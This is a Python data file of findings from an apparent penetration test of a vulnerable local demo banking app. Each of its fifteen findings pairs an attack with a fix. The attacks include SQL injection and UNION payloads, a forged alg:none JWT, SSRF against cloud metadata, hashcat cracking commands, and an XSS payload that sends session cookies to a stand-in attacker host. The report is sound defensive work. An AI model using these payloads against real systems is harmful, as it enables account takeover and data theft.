# -*- coding: utf-8 -*-
"""
Finding data for the Finwise penetration test report.
Each finding is self-contained: description, reproduction, evidence, impact, fix.
Kept separate from the HTML builder so the summary table and the detailed
write-ups are always generated from one source of truth.
"""

FINDINGS = [
    {
        "id": "FW-01",
        "title": "SQL Injection in login form leads to full authentication bypass",
        "severity": "Critical",
        "score": 9.8,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "owasp": "A03:2021 Injection",
        "cwe": "CWE-89: SQL Injection",
        "component": "POST /login  (username parameter)",
        "description": (
            "The login handler builds its SQL query by concatenating the submitted "
            "username and password hash directly into a string. No parameterisation "
            "or input validation is applied, so an attacker can alter the structure of "
            "the query. Supplying the username <code>admin'--</code> comments out the "
            "password comparison, causing the database to return the admin row and the "
            "application to issue a valid admin session token. Authentication is "
            "defeated with no knowledge of any password."
        ),
        "steps": [
            "Browse to <code>http://127.0.0.1:5000/login</code>.",
            "In the <b>Username</b> field enter: <code>admin'--</code> "
            "(note the trailing space after the two dashes).",
            "Enter any value in the <b>Password</b> field, e.g. <code>x</code>.",
            "Submit the form.",
            "Observe you are redirected to <code>/dashboard</code> and a "
            "<code>session_token</code> cookie is issued for the <code>admin</code> "
            "account. The <b>Admin</b> link now appears in the navigation bar.",
        ],
        "poc": (
            "The resulting server-side query becomes:<br>"
            "<code>SELECT * FROM users WHERE username = 'admin'--' AND password = '...'</code><br>"
            "Everything after <code>--</code> is treated as a comment, so only "
            "<code>username = 'admin'</code> is evaluated. The response sets an "
            "admin session cookie (see Evidence pair <code>pair-01</code>)."
        ),
        "evidence_img": "pair_shot_login.png",  # optional; falls back to text
        "evidence_caption": "Set-Cookie in the 302 response contains a token whose "
                            "decoded payload is {\"role\":\"admin\"}.",
        "impact": (
            "Complete authentication bypass and immediate administrative access to the "
            "platform, exposing every customer's balance and PII. The same injection "
            "point can be extended to read or modify arbitrary database records. For a "
            "financial application this is a worst-case, directly-exploitable flaw that "
            "requires no credentials and no user interaction."
        ),
        "remediation": (
            "Never build SQL by string concatenation. Use parameterised queries / "
            "prepared statements so user input is always treated as data, never as "
            "SQL. Validate the username against an allow-list of permitted characters, "
            "and verify the password with a constant-time comparison after hashing."
        ),
        "fix_code": (
            "# Vulnerable\n"
            "query = \"SELECT * FROM users WHERE username = '\" + username + \"'\"\n"
            "row = db.execute(query).fetchone()\n\n"
            "# Fixed - parameterised query\n"
            "row = db.execute(\n"
            "    \"SELECT * FROM users WHERE username = ?\", (username,)\n"
            ").fetchone()\n"
            "if row and verify_password(password, row['password']):\n"
            "    ...  # issue session"
        ),
    },
    {
        "id": "FW-02",
        "title": "JWT 'alg:none' accepted - session tokens can be forged without the key",
        "severity": "Critical",
        "score": 9.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
        "owasp": "A07:2021 Identification & Authentication Failures",
        "cwe": "CWE-347: Improper Verification of Cryptographic Signature",
        "component": "Session token verification (verify_jwt)",
        "description": (
            "The application authenticates requests with a JSON Web Token stored in the "
            "<code>session_token</code> cookie. The verification routine reads the "
            "<code>alg</code> field from the token header - which is attacker-controlled "
            "- and, when it is set to <code>none</code>, skips signature verification "
            "entirely. An attacker can therefore craft a token with any identity and "
            "role, including <code>role:admin</code>, without knowing the signing key."
        ),
        "steps": [
            "Base64url-encode the header <code>{\"alg\":\"none\",\"typ\":\"JWT\"}</code>.",
            "Base64url-encode a payload such as "
            "<code>{\"uid\":99,\"username\":\"attacker\",\"role\":\"admin\"}</code>.",
            "Join them with a dot and append a trailing dot (empty signature): "
            "<code>&lt;header&gt;.&lt;payload&gt;.</code>",
            "Send any request with "
            "<code>Cookie: session_token=&lt;forged token&gt;</code>.",
            "Access <code>/admin</code> - the full customer list (names, emails, SSNs, "
            "balances) is returned with HTTP 200.",
        ],
        "poc": (
            "A trailing-dot token with a <code>none</code> algorithm is accepted as a "
            "valid admin session. Evidence pair <code>pair-03</code> shows the forged "
            "cookie returning the admin customer table."
        ),
        "evidence_img": "shot_admin_customers.png",
        "evidence_caption": "The /admin customer table returned to a forged, unsigned "
                            "token - every customer SSN and balance is disclosed.",
        "impact": (
            "Any unauthenticated attacker can impersonate any user, including "
            "administrators, and gain full control of the application and its data. "
            "This single flaw collapses the entire authentication and authorisation "
            "model."
        ),
        "remediation": (
            "Never trust the algorithm declared in the token. Configure the JWT library "
            "to accept only an explicit allow-list of algorithms (e.g. "
            "<code>HS256</code>) and reject <code>none</code> outright. Use a vetted "
            "library rather than hand-rolled verification, and validate standard claims "
            "(exp, iss, aud)."
        ),
        "fix_code": (
            "import jwt  # PyJWT\n\n"
            "# Reject 'none' and algorithm confusion by pinning the algorithm:\n"
            "payload = jwt.decode(\n"
            "    token,\n"
            "    SECRET_KEY,\n"
            "    algorithms=['HS256'],   # explicit allow-list; 'none' is refused\n"
            "    options={'require': ['exp', 'iat']},\n"
            ")"
        ),
    },
    {
        "id": "FW-03",
        "title": "Broken access control - admin panel authorised by a forgeable role claim",
        "severity": "High",
        "score": 8.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
        "owasp": "A01:2021 Broken Access Control",
        "cwe": "CWE-285: Improper Authorization",
        "component": "GET /admin, GET /admin/support",
        "description": (
            "Administrative functions are gated solely on the <code>role</code> value "
            "carried inside the client-held JWT. Because that token can be forged "
            "(see FW-02) or re-signed with the weak key (see FW-04), the role check "
            "provides no real protection. There is no server-side verification that the "
            "authenticated principal actually holds an administrative role in the "
            "database."
        ),
        "steps": [
            "Authenticate as any low-privileged user, or forge a token per FW-02.",
            "Ensure the token payload contains <code>\"role\":\"admin\"</code>.",
            "Request <code>/admin</code> and <code>/admin/support</code>.",
            "Both administrative pages render in full for the non-admin principal.",
        ],
        "poc": (
            "The handler's only check is "
            "<code>if user.get('role') != 'admin'</code> against the decoded token, "
            "which the client controls."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Horizontal and vertical privilege escalation: a standard customer (or an "
            "anonymous attacker with a forged token) can read every customer's PII, "
            "view the support inbox, and operate administrative functionality."
        ),
        "remediation": (
            "Enforce authorisation on the server using the authenticated identity to "
            "look up the current role from the database on each request - never trust a "
            "role asserted by the client. Apply a centralised access-control check "
            "(deny by default) to every administrative route."
        ),
        "fix_code": (
            "def require_admin():\n"
            "    user = current_user()            # verified identity only\n"
            "    if not user:\n"
            "        abort(401)\n"
            "    row = db.execute('SELECT role FROM users WHERE id = ?',\n"
            "                     (user['uid'],)).fetchone()\n"
            "    if not row or row['role'] != 'admin':   # authoritative, server-side\n"
            "        abort(403)\n"
        ),
    },
    {
        "id": "FW-04",
        "title": "Weak, hard-coded JWT signing secret is brute-forceable offline",
        "severity": "High",
        "score": 8.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
        "owasp": "A07:2021 Identification & Authentication Failures",
        "cwe": "CWE-521 / CWE-798: Weak / Hard-coded Credentials",
        "component": "HS256 signing key (JWT_SECRET)",
        "description": (
            "The HMAC key used to sign session tokens is the short, dictionary-based "
            "value <code>s3cr3t</code>, hard-coded in the source. An attacker who "
            "obtains any single valid token (e.g. by registering an account) can crack "
            "the key offline in seconds with a wordlist, then sign tokens for any user "
            "and role."
        ),
        "steps": [
            "Register or log in to obtain one legitimate <code>session_token</code>.",
            "Run an offline cracker against the token, e.g. "
            "<code>hashcat -m 16500 token.txt rockyou.txt</code> or "
            "<code>jwt_tool &lt;token&gt; -C -d rockyou.txt</code>.",
            "The key <code>s3cr3t</code> is recovered almost instantly.",
            "Re-sign a token with <code>role:admin</code> using the recovered key.",
        ],
        "poc": (
            "Because the secret is a common wordlist entry, HS256 brute force against a "
            "captured token recovers it in well under a second on commodity hardware."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Full token forgery and account takeover of any user, including "
            "administrators - equivalent in effect to FW-02 but exploitable even if "
            "'none' were blocked."
        ),
        "remediation": (
            "Use a long (>= 256-bit) cryptographically-random key, injected from a "
            "secrets manager or environment variable - never committed to source. "
            "Rotate the key periodically and on suspected compromise. Prefer asymmetric "
            "signing (RS256/ES256) so the verifying service never holds the signing key."
        ),
        "fix_code": (
            "# Load a strong key from the environment / secrets manager, not source:\n"
            "import os\n"
            "JWT_SECRET = os.environ['JWT_SECRET']   # e.g. 48+ random bytes, base64\n"
            "# Generate once:  python -c \"import secrets;print(secrets.token_urlsafe(48))\""
        ),
    },
    {
        "id": "FW-05",
        "title": "Server-Side Request Forgery via avatar-import URL",
        "severity": "High",
        "score": 8.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N",
        "owasp": "A10:2021 Server-Side Request Forgery",
        "cwe": "CWE-918: Server-Side Request Forgery",
        "component": "POST /profile/avatar  (url parameter)",
        "description": (
            "The 'import avatar from URL' feature makes the server issue an HTTP request "
            "to a user-supplied URL and returns the response body to the user. There is "
            "no scheme restriction, host allow-list, or block on internal/loopback and "
            "link-local addresses. An attacker can make the server reach internal-only "
            "services and read their responses."
        ),
        "steps": [
            "Log in and open <code>/profile</code>.",
            "In <b>Image URL</b> submit an internal target, e.g. "
            "<code>http://127.0.0.1:5000/internal/secret</code>.",
            "The server fetches it and reflects the body - the internal API key is "
            "disclosed.",
            "Repeat against cloud metadata "
            "(<code>http://169.254.169.254/latest/meta-data/</code>) or other internal "
            "hosts/ports to map and loot the internal network.",
        ],
        "poc": (
            "The internal-only endpoint, which rejects non-loopback callers, is reached "
            "<i>by the server itself</i> and its secret (<code>fw_live_...</code>) is "
            "returned to the attacker. See Evidence pair <code>pair-05</code>."
        ),
        "evidence_img": "shot_ssrf.png",
        "evidence_caption": "The profile page echoes the internal secrets-service "
                            "response fetched server-side via SSRF.",
        "impact": (
            "Disclosure of internal secrets and the ability to pivot to internal "
            "services and cloud metadata (potentially yielding cloud credentials and "
            "full environment compromise). Scope is Changed because the impact lands on "
            "systems beyond the vulnerable component."
        ),
        "remediation": (
            "Do not fetch arbitrary user URLs. If remote import is required: enforce an "
            "allow-list of schemes (https only) and destination hosts; resolve the "
            "hostname and reject private, loopback, link-local and reserved IP ranges "
            "(and re-check after redirects to defeat DNS rebinding); disable redirects; "
            "set tight timeouts; and never return the raw response to the user."
        ),
        "fix_code": (
            "import ipaddress, socket\n"
            "from urllib.parse import urlparse\n\n"
            "def safe_fetch(url):\n"
            "    p = urlparse(url)\n"
            "    if p.scheme != 'https':\n"
            "        raise ValueError('scheme not allowed')\n"
            "    ip = ipaddress.ip_address(socket.gethostbyname(p.hostname))\n"
            "    if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:\n"
            "        raise ValueError('target not allowed')\n"
            "    return requests.get(url, timeout=3, allow_redirects=False)"
        ),
    },
    {
        "id": "FW-06",
        "title": "Stored XSS in support messages executes in the administrator's session",
        "severity": "High",
        "score": 7.6,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N",
        "owasp": "A03:2021 Injection",
        "cwe": "CWE-79: Cross-site Scripting (Stored)",
        "component": "POST /support  ->  GET /admin/support",
        "description": (
            "Support message bodies are stored verbatim and rendered without output "
            "encoding in the administrator's support inbox. Any user can submit a "
            "message containing JavaScript that will execute in the admin's browser the "
            "next time the inbox is viewed. Because the session token is held in a "
            "non-HttpOnly cookie (see FW-15 context), the script can read and exfiltrate "
            "it, leading to admin session hijacking and account takeover."
        ),
        "steps": [
            "Log in as any user and open <code>/support</code>.",
            "Submit a message whose body is a payload such as "
            "<code>&lt;img src=x onerror=\"fetch('//attacker/c?'+document.cookie)\"&gt;</code>.",
            "When an administrator opens <code>/admin/support</code>, the payload runs "
            "in their session and their <code>session_token</code> is sent to the "
            "attacker.",
            "Replay the stolen token to take over the admin account.",
        ],
        "poc": (
            "The screenshot below shows an injected script executing inside the admin "
            "inbox and reading <code>document.cookie</code>. (The cookie string is empty "
            "in this static capture because it was rendered from the saved HTML; in a "
            "live admin session the non-HttpOnly token is returned.)"
        ),
        "evidence_img": "shot_stored_xss.png",
        "evidence_caption": "Attacker-supplied script running in the admin support inbox "
                            "- proof of stored XSS and session-token access.",
        "impact": (
            "Administrator account takeover triggered simply by staff doing their job "
            "(reading support tickets). This is the pivot used in the end-to-end exploit "
            "chain in Section 8."
        ),
        "remediation": (
            "Contextually output-encode all user data on render (the templating engine's "
            "auto-escaping must not be bypassed). Add a strict Content-Security-Policy "
            "to block inline script, and set session cookies <code>HttpOnly</code> so "
            "script cannot read them. Validate/sanitise rich input server-side with a "
            "vetted sanitiser if HTML must be allowed."
        ),
        "fix_code": (
            "{# Jinja auto-escapes by default - do NOT mark untrusted data |safe #}\n"
            "<div>{{ message.body }}</div>\n\n"
            "# And set the cookie HttpOnly so XSS cannot read it:\n"
            "resp.set_cookie('session_token', token, httponly=True,\n"
            "                secure=True, samesite='Strict')"
        ),
    },
    {
        "id": "FW-07",
        "title": "Debug mode enabled - verbose errors and interactive debugger exposed",
        "severity": "High",
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "owasp": "A05:2021 Security Misconfiguration",
        "cwe": "CWE-489 / CWE-215: Active Debug Code / Information Exposure",
        "component": "Flask app.run(debug=True); unhandled error paths",
        "description": (
            "The application runs with Flask debug mode enabled. Unhandled exceptions "
            "return full stack traces, source snippets, local variables and the "
            "interactive Werkzeug debugger. Several handlers also echo raw database "
            "errors and the offending SQL string back to the client. This leaks "
            "application internals and, where the debugger PIN is weak or disabled, "
            "allows arbitrary Python execution (remote code execution) on the server."
        ),
        "steps": [
            "Trigger an error, e.g. submit username <code>admin'</code> (unbalanced "
            "quote) at <code>/login</code>.",
            "Observe the verbose error page disclosing the SQL query and schema "
            "(Evidence pair <code>pair-07</code>).",
            "Where an unhandled exception path is reached, the Werkzeug interactive "
            "debugger console is presented, enabling code execution if the PIN is "
            "bypassed.",
        ],
        "poc": (
            "The login error handler returns the failing query and exception text "
            "directly to the browser, confirming debug behaviour and schema disclosure."
        ),
        "evidence_img": "shot_verbose_error.png",
        "evidence_caption": "Verbose database error disclosing the query structure and "
                            "the users-table schema.",
        "impact": (
            "Disclosure of source, schema and configuration greatly accelerates further "
            "attacks; an exposed/weak debugger escalates to full remote code execution "
            "and server compromise. Debug mode must never be enabled in any shared or "
            "production environment."
        ),
        "remediation": (
            "Disable debug mode in all non-local environments "
            "(<code>debug=False</code>); run under a production WSGI server (gunicorn/"
            "uWSGI). Return generic error pages, log details server-side only, and never "
            "echo exception or SQL text to clients."
        ),
        "fix_code": (
            "# Production entrypoint - never debug=True off localhost\n"
            "# gunicorn -w 4 -b 127.0.0.1:8000 app:app\n"
            "app.run(debug=False)\n\n"
            "@app.errorhandler(Exception)\n"
            "def handle(e):\n"
            "    app.logger.exception(e)          # detail stays server-side\n"
            "    return render_template('error.html'), 500   # generic message"
        ),
    },
    {
        "id": "FW-08",
        "title": "Weak default administrator credentials; no lockout or MFA",
        "severity": "High",
        "score": 8.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
        "owasp": "A07:2021 Identification & Authentication Failures",
        "cwe": "CWE-1392 / CWE-307: Default Credentials / No Anti-Automation",
        "component": "Authentication (admin account, /login)",
        "description": (
            "The administrator account ships with the weak, guessable password "
            "<code>admin123</code>, and the login endpoint enforces no rate limiting, "
            "account lockout, or multi-factor authentication. The registration endpoint "
            "also enforces no password policy. These weaknesses permit credential "
            "guessing and automated brute-force / credential-stuffing attacks."
        ),
        "steps": [
            "Submit <code>admin / admin123</code> at <code>/login</code> - access is "
            "granted.",
            "Observe repeated failed logins are never throttled or locked out, enabling "
            "automated guessing.",
        ],
        "poc": (
            "The seeded admin password <code>admin123</code> is a top-20 weak password "
            "and is accepted; no protective controls fire on repeated attempts."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Trivial administrative compromise via guessing, and exposure to large-scale "
            "automated attacks against all accounts."
        ),
        "remediation": (
            "Force a change of any default credential on first use; enforce a strong "
            "password policy and screen against breached-password lists; add rate "
            "limiting and progressive lockout; and require MFA for administrative "
            "accounts."
        ),
        "fix_code": (
            "# Rate limit + lockout (example with Flask-Limiter)\n"
            "@limiter.limit('5 per minute')\n"
            "@app.route('/login', methods=['POST'])\n"
            "def login(): ...\n"
            "# Enforce policy at registration; require MFA for role='admin'."
        ),
    },
    {
        "id": "FW-09",
        "title": "IDOR - any authenticated user can read any account's balance and SSN",
        "severity": "Medium",
        "score": 6.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "owasp": "A01:2021 Broken Access Control",
        "cwe": "CWE-639: Authorization Bypass Through User-Controlled Key",
        "component": "GET /api/account/<id>",
        "description": (
            "The account API returns the record identified by the numeric path "
            "parameter after checking only that the caller holds <i>a</i> valid session "
            "- not that the record belongs to them. By incrementing the id, any logged-in "
            "user can enumerate and read every account, including balances, email, role "
            "and Social Security Numbers."
        ),
        "steps": [
            "Log in as a low-privileged user (e.g. <code>bob</code>).",
            "Request <code>/api/account/1</code>, <code>/api/account/2</code>, ... "
            "incrementing the id.",
            "Each request returns another customer's full record (SSN, balance, role).",
        ],
        "poc": (
            "As <code>bob</code>, <code>GET /api/account/1</code> returns the admin "
            "record including <code>\"ssn\":\"000-00-0001\"</code> and "
            "<code>\"balance\":500000</code>. See Evidence pair <code>pair-02</code>."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Mass disclosure of customer PII and financial data through simple id "
            "enumeration - a reportable data breach under most privacy regimes."
        ),
        "remediation": (
            "Enforce object-level authorisation on every request: confirm the "
            "authenticated user owns (or is explicitly permitted to access) the "
            "requested object. Prefer non-sequential identifiers (UUIDs) as "
            "defence-in-depth, and never return more fields than the caller needs."
        ),
        "fix_code": (
            "@app.route('/api/account/<int:account_id>')\n"
            "def api_account(account_id):\n"
            "    user = current_user() or abort(401)\n"
            "    if account_id != user['uid'] and not is_admin(user):\n"
            "        abort(403)           # ownership check\n"
            "    ...                      # return minimal fields only"
        ),
    },
    {
        "id": "FW-10",
        "title": "IDOR - user profile PII exposed via enumerable identifier",
        "severity": "Medium",
        "score": 6.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "owasp": "A01:2021 Broken Access Control",
        "cwe": "CWE-639: Authorization Bypass Through User-Controlled Key",
        "component": "GET /api/user/<id>",
        "description": (
            "A second endpoint exhibits the same missing object-level authorisation, "
            "returning name, email and SSN for any user id supplied by any authenticated "
            "caller. It provides an additional PII-harvesting path independent of "
            "FW-09."
        ),
        "steps": [
            "Authenticate as any user.",
            "Enumerate <code>/api/user/1..N</code>.",
            "Harvest name, email and SSN for every user.",
        ],
        "poc": (
            "The handler looks up the record by path id with no ownership check, "
            "mirroring FW-09."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Bulk PII harvesting suitable for phishing, identity theft and fraud."
        ),
        "remediation": (
            "Apply the same ownership/role authorisation as FW-09, return only the "
            "minimum necessary fields, and consider rate-limiting profile reads to slow "
            "enumeration."
        ),
        "fix_code": (
            "# Reuse a single central authorisation helper for every object route:\n"
            "assert_can_access(user, target_user_id)   # raises 403 otherwise"
        ),
    },
    {
        "id": "FW-11",
        "title": "UNION-based SQL Injection in transaction search dumps the users table",
        "severity": "Medium",
        "score": 6.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "owasp": "A03:2021 Injection",
        "cwe": "CWE-89: SQL Injection",
        "component": "GET /search  (q parameter)",
        "description": (
            "The transaction-search query concatenates the <code>q</code> parameter into "
            "a <code>LIKE</code> clause. A UNION-based payload lets an authenticated user "
            "append arbitrary SELECTs and read any table, including usernames and "
            "password hashes."
        ),
        "steps": [
            "Log in and browse to <code>/search</code>.",
            "Submit "
            "<code>x%' UNION SELECT username, id, password FROM users-- -</code> as the "
            "query.",
            "The results table now lists every username and MD5 password hash.",
        ],
        "poc": (
            "The admin hash <code>0192023a7bbd73250516f069df18b500</code> "
            "(= <code>admin123</code>) is returned in the search results - see the "
            "screenshot and Evidence pair <code>pair-04</code>."
        ),
        "evidence_img": "shot_union_sqli.png",
        "evidence_caption": "UNION injection returning usernames and MD5 password hashes "
                            "from the users table.",
        "impact": (
            "Full database read access, including credential hashes that (being unsalted "
            "MD5, FW-14) are trivially cracked - chaining to complete account takeover."
        ),
        "remediation": (
            "Use parameterised queries for the search filter and escape LIKE "
            "wildcards. Apply least-privilege database accounts so the web user cannot "
            "read sensitive tables unnecessarily."
        ),
        "fix_code": (
            "like = '%' + q.replace('%','\\\\%').replace('_','\\\\_') + '%'\n"
            "rows = db.execute(\n"
            "    \"SELECT counterparty, amount, note FROM transactions \"\n"
            "    \"WHERE user_id = ? AND note LIKE ? ESCAPE '\\\\'\",\n"
            "    (user['uid'], like),\n"
            ").fetchall()"
        ),
    },
    {
        "id": "FW-12",
        "title": "Reflected XSS in the search results page",
        "severity": "Medium",
        "score": 6.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "owasp": "A03:2021 Injection",
        "cwe": "CWE-79: Cross-site Scripting (Reflected)",
        "component": "GET /search  (q parameter reflected)",
        "description": (
            "The search term is reflected into the HTML response without output "
            "encoding, so a crafted link causes attacker-controlled script to run in the "
            "victim's browser in the application's origin."
        ),
        "steps": [
            "Craft "
            "<code>/search?q=&lt;script&gt;alert(document.domain)&lt;/script&gt;</code>.",
            "Send the link to an authenticated victim.",
            "On load, the script executes in the Finwise origin.",
        ],
        "poc": (
            "The payload is reflected verbatim and executes; the screenshot shows script "
            "running and reading <code>document.domain</code>. See Evidence pair "
            "<code>pair-06</code>."
        ),
        "evidence_img": "shot_reflected_xss.png",
        "evidence_caption": "Reflected payload executing in the search page.",
        "impact": (
            "Session actions on behalf of the victim, phishing, and - combined with the "
            "non-HttpOnly cookie - potential token theft."
        ),
        "remediation": (
            "Output-encode all reflected values (rely on template auto-escaping), add a "
            "strict Content-Security-Policy, and set cookies HttpOnly."
        ),
        "fix_code": (
            "{# Let the template engine escape it; never concatenate raw HTML #}\n"
            "<p class=\"muted\">Showing results for: {{ q }}</p>"
        ),
    },
    {
        "id": "FW-13",
        "title": "Stored XSS in transfer note renders on the recipient's activity feed",
        "severity": "Medium",
        "score": 5.4,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N",
        "owasp": "A03:2021 Injection",
        "cwe": "CWE-79: Cross-site Scripting (Stored)",
        "component": "POST /transfer (note) -> GET /activity",
        "description": (
            "The free-text note attached to a money transfer is stored and later "
            "rendered unescaped on the recipient's activity feed. An attacker can send a "
            "tiny transfer with a scripted note that executes in any recipient's "
            "browser."
        ),
        "steps": [
            "Log in and open <code>/transfer</code>.",
            "Send a small amount to a target user with the note "
            "<code>&lt;img src=x onerror=alert(1)&gt;</code>.",
            "When the recipient opens <code>/activity</code>, the script runs.",
        ],
        "poc": (
            "The note is inserted into the activity table with no encoding, so stored "
            "script executes for the recipient."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Worm-like user-to-user XSS enabling session actions against other customers; "
            "lower sensitivity target than FW-06 but broadly reachable."
        ),
        "remediation": (
            "Output-encode the note on render, deploy CSP, and set cookies HttpOnly, as "
            "for FW-06/FW-12."
        ),
        "fix_code": (
            "{# auto-escaped #}\n"
            "<td>{{ txn.note }}</td>"
        ),
    },
    {
        "id": "FW-14",
        "title": "Passwords stored as unsalted MD5",
        "severity": "Medium",
        "score": 5.9,
        "vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "owasp": "A02:2021 Cryptographic Failures",
        "cwe": "CWE-916 / CWE-759: Weak Password Hash / Unsalted Hash",
        "component": "Password storage (md5())",
        "description": (
            "User passwords are stored as unsalted MD5 hashes. MD5 is fast and broken "
            "for password storage; the absence of a per-user salt enables rainbow-table "
            "lookups and lets identical passwords be spotted across accounts. Once the "
            "hashes are obtained (e.g. via FW-01/FW-11) they are cracked almost "
            "instantly."
        ),
        "steps": [
            "Obtain hashes via FW-11 (UNION SQLi).",
            "Crack with "
            "<code>hashcat -m 0 hashes.txt rockyou.txt</code>.",
            "Plaintext passwords are recovered in seconds.",
        ],
        "poc": (
            "<code>0192023a7bbd73250516f069df18b500</code> reverses to "
            "<code>admin123</code> via a public rainbow table instantly."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "A database read turns directly into plaintext credentials, enabling account "
            "takeover and credential reuse against other services. Defence-in-depth "
            "failure that amplifies every injection/IDOR finding."
        ),
        "remediation": (
            "Hash passwords with a memory-hard, salted algorithm designed for the "
            "purpose - Argon2id (preferred), scrypt, or bcrypt - with appropriate cost "
            "parameters. Re-hash on next login during migration."
        ),
        "fix_code": (
            "from argon2 import PasswordHasher\n"
            "ph = PasswordHasher()\n"
            "stored = ph.hash(password)          # unique salt + tunable cost\n"
            "ph.verify(stored, submitted_password)   # constant-time verify"
        ),
    },
    {
        "id": "FW-15",
        "title": "Missing HTTP security headers (CSP, HSTS, anti-framing, nosniff)",
        "severity": "Low",
        "score": 4.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N",
        "owasp": "A05:2021 Security Misconfiguration",
        "cwe": "CWE-693: Protection Mechanism Failure",
        "component": "All HTTP responses",
        "description": (
            "Responses set none of the standard security headers. There is no "
            "Content-Security-Policy (no defence-in-depth against the XSS findings), no "
            "X-Frame-Options/frame-ancestors (clickjacking), no X-Content-Type-Options "
            "(MIME sniffing), and no HSTS. The session cookie is also not marked "
            "HttpOnly/Secure, which is what makes the XSS-to-token-theft chain possible."
        ),
        "steps": [
            "Request any page and inspect the response headers.",
            "Confirm CSP, X-Frame-Options, X-Content-Type-Options and HSTS are all "
            "absent.",
        ],
        "poc": (
            "No security headers are present on any response (see any Evidence pair's "
            "response section)."
        ),
        "evidence_img": None,
        "evidence_caption": "",
        "impact": (
            "Removes layered defences, making the XSS and clickjacking findings easier "
            "to exploit and increasing blast radius."
        ),
        "remediation": (
            "Add security headers to every response (e.g. via Flask-Talisman): a strict "
            "CSP, <code>X-Content-Type-Options: nosniff</code>, "
            "<code>X-Frame-Options: DENY</code>, HSTS on HTTPS, and mark cookies "
            "<code>HttpOnly; Secure; SameSite</code>."
        ),
        "fix_code": (
            "@app.after_request\n"
            "def headers(resp):\n"
            "    resp.headers['Content-Security-Policy'] = \"default-src 'self'\"\n"
            "    resp.headers['X-Content-Type-Options'] = 'nosniff'\n"
            "    resp.headers['X-Frame-Options'] = 'DENY'\n"
            "    resp.headers['Strict-Transport-Security'] = 'max-age=63072000'\n"
            "    return resp"
        ),
    },
]
